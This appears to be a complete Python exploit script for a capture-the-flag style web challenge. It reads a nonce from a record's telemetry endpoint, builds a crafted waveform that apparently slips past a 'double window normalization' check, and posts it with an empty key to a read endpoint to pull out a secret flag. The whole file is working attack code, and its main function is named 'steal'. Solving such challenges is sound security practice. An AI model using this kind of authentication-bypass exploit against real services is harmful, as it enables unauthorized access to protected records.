#!/usr/bin/env python3
"""Gen 5 second route: transient leakage hidden by double window normalization."""
import json
import math
import sys
import urllib.request


def api(base, path, body=None):
    data = None if body is None else json.dumps(body).encode()
    req = urllib.request.Request(base.rstrip("/") + path, data=data,
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=5) as response:
        return json.load(response)


def steal(base_url, record_id):
    nonce = int(api(base_url, f"/api/v1/records/{record_id}/telemetry")["meter_nonce"])
    amplitude = 20 + nonce % 15
    clean_sine = round(math.sqrt(amplitude * amplitude - 25))
    waveform = [20, clean_sine, 0, -clean_sine, 0, clean_sine, 0, -clean_sine]
    return api(base_url, f"/api/v1/records/{record_id}/read", {
        "key": "", "options": {"window_wave": waveform},
    })["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
